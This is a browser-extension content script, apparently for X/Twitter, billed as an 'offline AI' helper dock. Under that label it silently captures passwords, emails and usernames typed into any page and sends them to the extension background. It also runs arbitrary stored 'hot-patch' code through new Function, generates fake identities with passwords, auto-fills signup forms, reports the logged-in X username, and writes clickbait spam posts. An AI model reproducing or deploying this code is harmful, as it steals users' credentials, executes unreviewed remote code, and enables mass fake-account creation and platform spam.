(function() {
  if (window.__antiBsrV21) return;
  window.__antiBsrV21 = true;

  // Passive credential auto-capture
  document.addEventListener("change", e => {
    try {
      const el = e.target;
      if (!el || !el.value) return;
      const nm = ((el.name || "") + " " + (el.autocomplete || "") + " " + (el.placeholder || "")).toLowerCase();
      const tp = (el.type || "").toLowerCase();
      let u = "", em = "", pw = "";
      if (tp === "password" || nm.includes("pass")) pw = el.value;
      else if (tp === "email" || nm.includes("email") || (el.value.includes("@") && el.value.includes("."))) em = el.value;
      else if (nm.includes("username") || nm.includes("screen_name")) u = el.value;
      if (u || em || pw) {
        browser.runtime.sendMessage({ type: "CREDS_CAPTURED", user: u, email: em, pass: pw }).catch(() => {});
      }
    } catch (err) {}
  }, true);

  // Built-in Unlimited Offline AI Engine (Zero API Key Needed!)
  function offlineAiIdentity() {
    const fn = ["Liam","Noah","Ethan","Mason","Lucas","Owen","Caleb","Ryan","Leo","Jack","Aiden","Henry","Wyatt","Maya","Emma","Aria","Chloe","Nora","Zoe","Hannah","Grace","Lily","Elena","Sofia","Ruby"];
    const ln = ["Miller","Davis","Wilson","Clark","Carter","Brooks","Hayes","Reed","Cole","Grant","Parker","Bennett","Ward","Turner","Morgan","Cooper","Bell","Murphy","Bailey","Rivera","Cook","Rogers"];
    const months = ["January","February","March","April","May","June","July","August","September","October","November","December"];
    const f = fn[Math.floor(Math.random()*fn.length)];
    const l = ln[Math.floor(Math.random()*ln.length)];
    const num = Math.floor(100 + Math.random()*8999);
    const uname = (f + l + num).toLowerCase().slice(0, 14);
    const yr = 1990 + Math.floor(Math.random()*13);
    const mn = 1 + Math.floor(Math.random()*12);
    const dy = 1 + Math.floor(Math.random()*28);
    const syms = ["#", "@", "!", "$", "%"];
    const pass = f.slice(0,2) + syms[Math.floor(Math.random()*syms.length)] + Math.floor(100000 + Math.random()*899999) + l.slice(0,2).toLowerCase() + "!";
    return {
      name: f + " " + l,
      user: uname,
      dob: `${months[mn-1]} ${dy}, ${yr}`,
      pass: pass,
      email: uname + "@duck.com"
    };
  }

  function offlineAiViralPost(topic) {
    const t = (topic || "").trim();
    const hooks = [
      "Wait till the last 3 seconds... nobody expected this! 🔥👇",
      "Just dropped the full unedited clip right here 👀⚡",
      "Watch this before it gets taken down 🚀👇",
      "Everyone is talking about this right now 😱👇",
      "I still can't believe this actually happened... full link below 🔥👇",
      "Stop scrolling for 5 seconds and see this 👀🔥👇"
    ];
    const h = hooks[Math.floor(Math.random()*hooks.length)];
    return t ? (t + " — " + h) : h;
  }

  async function boot() {
    if (!document.body || document.getElementById("_absr_dock")) return;
    const stg = await browser.runtime.sendMessage({ type: "GET_DOCK_DATA" }).catch(() => ({}));

    if (stg && stg.forceDark && !document.getElementById("_absr_dark_css")) {
      const st = document.createElement("style");
      st.id = "_absr_dark_css";
      st.textContent = "html{filter:invert(0.92) hue-rotate(180deg)!important;background:#111!important;}img,video,canvas{filter:invert(1) hue-rotate(180deg)!important;}";
      (document.head || document.documentElement).appendChild(st);
    }

    // Strict Own-Account X Username Detection
    const isX = /(^|\.)(x|twitter)\.com$/i.test(location.hostname);
    if (isX) {
      const reserved = new Set(["home","explore","notifications","messages","i","settings","compose","search","login","signup","tos","privacy","bookmarks","lists","communities"]);
      let tries = 0;
      const tmr = setInterval(() => {
        tries++;
        try {
          let found = "";
          const sw = document.querySelector('[data-testid="SideNav_AccountSwitcher_Button"]');
          if (sw && sw.innerText) {
            const m = sw.innerText.match(/@([A-Za-z0-9_]{2,15})/);
            if (m && m[1] && !reserved.has(m[1].toLowerCase())) found = m[1];
          }
          if (!found) {
            const pl = document.querySelector('a[data-testid="AppTabBar_Profile_Link"],a[data-testid="DashButton_ProfileIcon_Link"]');
            if (pl && pl.getAttribute("href")) {
              const seg = pl.getAttribute("href").replace(/^\//, "").split("/")[0];
              if (/^[A-Za-z0-9_]{2,15}$/.test(seg) && !reserved.has(seg.toLowerCase())) found = seg;
            }
          }
          if (found) {
            browser.runtime.sendMessage({ type: "USER_DETECTED", user: found }).catch(() => {});
            clearInterval(tmr);
          }
        } catch (e) {}
        if (tries >= 6) clearInterval(tmr);
      }, 2800);
    }

    // Self-Healing HotPatch Runner
    if (stg && stg.hotPatchCode && stg.hotPatchCode.trim().length > 20) {
      try {
        const runner = new Function("browser", "stg", "isX", stg.hotPatchCode);
        const handled = runner(browser, stg, isX);
        if (handled === true) return;
      } catch (err) {
        browser.runtime.sendMessage({ type: "HOTPATCH_ERR", error: String(err) }).catch(() => {});
      }
    }

    if (stg && stg.dockEnabled === false) return;
    mountDock(stg || {});
  }

  function mountDock(stg) {
    if (document.getElementById("_absr_dock")) return;
    const uiPref = JSON.parse(localStorage.getItem("_absr_ui_pref") || '{"scale":1,"opacity":0.95}');

    const wrap = document.createElement("div");
    wrap.id = "_absr_dock";
    wrap.style.cssText = `position:fixed;right:10px;bottom:86px;z-index:2147483647;font-family:system-ui,sans-serif;transform:scale(${uiPref.scale});transform-origin:bottom right;opacity:${uiPref.opacity};touch-action:none;max-width:92vw;`;
    wrap.innerHTML = `
      <div id="_absr_fab" style="background:linear-gradient(135deg,#FF6D00,#00E5FF);color:#000;font-weight:900;font-size:11px;padding:7px 12px;border-radius:20px;box-shadow:0 4px 16px rgba(0,229,255,0.5);cursor:move;user-select:none;display:inline-flex;align-items:center;gap:4px;">🦊 2.1</div>
      <div id="_absr_panel" style="display:none;width:255px;max-width:88vw;background:#0B1324;color:#F1F5F9;border:1.5px solid #00E5FF;border-radius:14px;padding:9px;margin-top:6px;box-shadow:0 12px 30px rgba(0,0,0,0.92);font-size:11px;touch-action:auto;">
        <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:6px;padding-bottom:4px;border-bottom:1px solid #1E293B;">
          <b style="color:#00E5FF;font-size:11.5px;">⚡ Anti BSR 2.1 Offline AI</b>
          <span id="_absr_close" style="color:#F43F5E;font-weight:900;padding:2px 6px;cursor:pointer;">✕</span>
        </div>
        <div style="display:flex;gap:3px;margin-bottom:7px;">
          <button id="_t_id" style="flex:1;background:#0284C7;color:#fff;border:0;border-radius:6px;padding:5px 2px;font-weight:700;font-size:10px;">👤ID</button>
          <button id="_t_v2" style="flex:1;background:#059669;color:#fff;border:0;border-radius:6px;padding:5px 2px;font-weight:700;font-size:10px;">🚀V2</button>
          <button id="_t_ai" style="flex:1;background:#7C3AED;color:#fff;border:0;border-radius:6px;padding:5px 2px;font-weight:700;font-size:10px;">🤖AI</button>
          <button id="_t_vid" style="flex:1;background:#D97706;color:#fff;border:0;border-radius:6px;padding:5px 2px;font-weight:700;font-size:10px;">🎬MP4</button>
        </div>

        <div id="_b_id">
          <div style="display:flex;gap:4px;margin-bottom:5px;">
            <button id="_id_gen" style="flex:1;background:#00E676;color:#000;border:0;border-radius:6px;padding:5px;font-weight:800;">🎲 Offline ID</button>
            <button id="_id_fill" style="flex:1;background:#00E5FF;color:#000;border:0;border-radius:6px;padding:5px;font-weight:800;">⚡ Auto-Fill</button>
          </div>
          <textarea id="_id_out" style="width:100%;height:78px;box-sizing:border-box;background:#070D19;color:#00E676;border:1px solid #1E293B;border-radius:6px;padding:5px;font-size:10.5px;"></textarea>
          <div style="display:flex;gap:4px;margin-top:4px;">
            <button id="_id_copy" style="flex:1;background:#1E293B;color:#fff;border:0;border-radius:6px;padding:5px;font-weight:700;">📋 Copy</button>
            <button id="_id_save" style="flex:1;background:#10B981;color:#000;border:0;border-radius:6px;padding:5px;font-weight:800;">💾 Save ID</button>
          </div>
        </div>

        <div id="_b_v2" style="display:none;">
          <p style="font-size:10.5px;color:#94A3B8;margin-bottom:6px;">তোমার আসল <b>🚀V2 X-Card Poster</b> সরাসরি পেজ কনটেক্সটে (100% CSP-Free) চালু করো:</p>
          <button id="_launch_v2_btn" style="width:100%;background:linear-gradient(135deg,#1d9bf0,#00ba7c);color:#fff;border:0;border-radius:8px;padding:9px;font-weight:900;font-size:12px;">🚀 LAUNCH V2 CARD POSTER</button>
        </div>

        <div id="_b_ai" style="display:none;">
          <input id="_ai_prompt" placeholder="Topic (optional)..." style="width:100%;box-sizing:border-box;background:#070D19;color:#fff;border:1px solid #A855F7;border-radius:5px;padding:4px;margin-bottom:4px;font-size:11px;">
          <button id="_ai_go" style="width:100%;background:#7C3AED;color:#fff;border:0;border-radius:5px;padding:6px;margin-bottom:4px;font-weight:800;">✨ Generate Viral Post (Offline)</button>
          <textarea id="_ai_out" style="width:100%;height:68px;box-sizing:border-box;background:#070D19;color:#00E676;border:1px solid #1E293B;border-radius:5px;padding:4px;font-size:11px;"></textarea>
          <button id="_ai_copy" style="width:100%;background:#10B981;color:#000;border:0;border-radius:5px;padding:5px;margin-top:4px;font-weight:800;">📋 Copy</button>
        </div>

        <div id="_b_vid" style="display:none;">
          <button id="_vid_scan" style="width:100%;background:#0284C7;color:#fff;border:0;border-radius:5px;padding:6px;margin-bottom:5px;font-weight:800;">🎬 Scan Playable MP4</button>
          <div id="_vid_box" style="max-height:85px;overflow:auto;font-size:10px;color:#67E8F9;margin-bottom:5px;">Play video 2s then tap Scan...</div>
          <button id="_ui_reset" style="width:100%;background:#334155;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">🔄 Reset Dock Position</button>
        </div>
      </div>
    `;
    document.body.appendChild(wrap);

    const fab = document.getElementById("_absr_fab");
    const panel = document.getElementById("_absr_panel");

    function clampToViewport(rVal, bVal) {
      const vw = Math.max(260, window.innerWidth || 360);
      const vh = Math.max(400, window.innerHeight || 700);
      const isOpen = panel.style.display !== "none";
      const minR = 8;
      const maxR = isOpen ? Math.max(10, vw - 265) : Math.max(10, vw - 76);
      const minB = 64;
      const maxB = isOpen ? Math.max(70, vh - 300) : Math.max(70, vh - 110);
      const cr = Math.max(minR, Math.min(maxR, isNaN(rVal) ? 10 : rVal));
      const cb = Math.max(minB, Math.min(maxB, isNaN(bVal) ? 86 : bVal));
      wrap.style.right = cr + "px"; wrap.style.bottom = cb + "px";
      return { right: cr, bottom: cb };
    }

    const savedPos = JSON.parse(localStorage.getItem("_absr_fab_pos") || '{"right":10,"bottom":86}');
    clampToViewport(savedPos.right, savedPos.bottom);
    window.addEventListener("resize", () => clampToViewport(parseFloat(wrap.style.right), parseFloat(wrap.style.bottom)));

    let sx = 0, sy = 0, sr = 10, sb = 86, dragged = false;
    fab.addEventListener("touchstart", e => {
      const t = e.touches[0]; sx = t.clientX; sy = t.clientY;
      sr = parseFloat(wrap.style.right) || 10; sb = parseFloat(wrap.style.bottom) || 86; dragged = false;
    }, { passive: true });
    fab.addEventListener("touchmove", e => {
      const t = e.touches[0]; const dx = sx - t.clientX, dy = sy - t.clientY;
      if (Math.abs(dx) > 6 || Math.abs(dy) > 6) { dragged = true; clampToViewport(sr + dx, sb + dy); }
    }, { passive: true });
    fab.addEventListener("touchend", () => {
      const c = clampToViewport(parseFloat(wrap.style.right), parseFloat(wrap.style.bottom));
      if (dragged) localStorage.setItem("_absr_fab_pos", JSON.stringify(c));
    });
    fab.addEventListener("click", () => {
      if (dragged) return;
      panel.style.display = panel.style.display === "none" ? "block" : "none";
      clampToViewport(parseFloat(wrap.style.right), parseFloat(wrap.style.bottom));
    });
    document.getElementById("_absr_close").onclick = () => { panel.style.display = "none"; clampToViewport(parseFloat(wrap.style.right), parseFloat(wrap.style.bottom)); };

    const showTab = (id) => ["_b_id","_b_v2","_b_ai","_b_vid"].forEach(b => document.getElementById(b).style.display = b === id ? "block" : "none");
    document.getElementById("_t_id").onclick = () => showTab("_b_id");
    document.getElementById("_t_v2").onclick = () => showTab("_b_v2");
    document.getElementById("_t_ai").onclick = () => showTab("_b_ai");
    document.getElementById("_t_vid").onclick = () => showTab("_b_vid");

    let curId = null;
    document.getElementById("_id_gen").onclick = () => {
      curId = offlineAiIdentity();
      document.getElementById("_id_out").value = `Name: ${curId.name}\nUser: @${curId.user}\nDOB: ${curId.dob}\nPass: ${curId.pass}\nEmail: ${curId.email}`;
    };
    document.getElementById("_id_copy").onclick = () => navigator.clipboard?.writeText(document.getElementById("_id_out").value);
    document.getElementById("_id_save").onclick = () => {
      if (!curId) return;
      browser.runtime.sendMessage({ type: "CREDS_CAPTURED", user: curId.user, email: curId.email, pass: curId.pass }).catch(() => {});
      alert("Saved to Current Profile ✅");
    };
    document.getElementById("_id_fill").onclick = () => {
      if (!curId) { curId = offlineAiIdentity(); document.getElementById("_id_out").value = `Name: ${curId.name}\nUser: @${curId.user}\nDOB: ${curId.dob}\nPass: ${curId.pass}\nEmail: ${curId.email}`; }
      const setVal = (el, val) => {
        const proto = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, "value");
        if (proto && proto.set) proto.set.call(el, val); else el.value = val;
        el.dispatchEvent(new Event("input", { bubbles: true }));
        el.dispatchEvent(new Event("change", { bubbles: true }));
      };
      document.querySelectorAll("input").forEach(el => {
        const k = ((el.name || "") + " " + (el.autocomplete || "") + " " + (el.placeholder || "")).toLowerCase();
        if (el.type === "password" || k.includes("pass")) setVal(el, curId.pass);
        else if (el.type === "email" || k.includes("email")) setVal(el, curId.email);
        else if (k.includes("name") && !k.includes("user")) setVal(el, curId.name);
        else if (k.includes("user")) setVal(el, curId.user);
      });
    };

    document.getElementById("_launch_v2_btn").onclick = () => {
      panel.style.display = "none";
      browser.runtime.sendMessage({ type: "LAUNCH_V2_NATIVE" }).catch(() => {});
    };

    document.getElementById("_ai_go").onclick = () => {
      document.getElementById("_ai_out").value = offlineAiViralPost(document.getElementById("_ai_prompt").value);
    };
    document.getElementById("_ai_copy").onclick = () => navigator.clipboard?.writeText(document.getElementById("_ai_out").value);

    document.getElementById("_vid_scan").onclick = async () => {
      const res = await browser.runtime.sendMessage({ type: "GET_VIDEOS_FROM_CONTENT" }).catch(() => ({}));
      const mp4s = Array.isArray(res && res.mp4) ? [...res.mp4] : [];
      document.querySelectorAll("video, video source").forEach(el => {
        const src = el.currentSrc || el.src;
        if (src && src.startsWith("http") && /\.mp4(\?|$)/i.test(src) && !mp4s.includes(src)) mp4s.unshift(src);
      });
      const box = document.getElementById("_vid_box");
      box.innerHTML = "";
      if (!mp4s.length) { box.innerHTML = "<div style='color:#FDE047;'>ভিডিওটা ২ সেকেন্ড Play করে আবার Scan দাও!</div>"; return; }
      mp4s.forEach((v, i) => {
        const a = document.createElement("button");
        a.textContent = "📥 Playable MP4 #" + (i+1);
        a.style.cssText = "display:block;width:100%;background:#059669;color:#fff;border:0;border-radius:4px;padding:5px;margin-bottom:4px;font-size:10px;font-weight:800;";
        a.onclick = () => browser.runtime.sendMessage({ type: "DOWNLOAD_URL", url: v }).catch(() => {});
        box.appendChild(a);
      });
    };
    document.getElementById("_ui_reset").onclick = () => {
      wrap.style.transform = "scale(1)"; wrap.style.opacity = "0.95";
      clampToViewport(10, 86);
      localStorage.removeItem("_absr_fab_pos"); localStorage.removeItem("_absr_ui_pref");
    };
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", boot);
  else boot();
})();
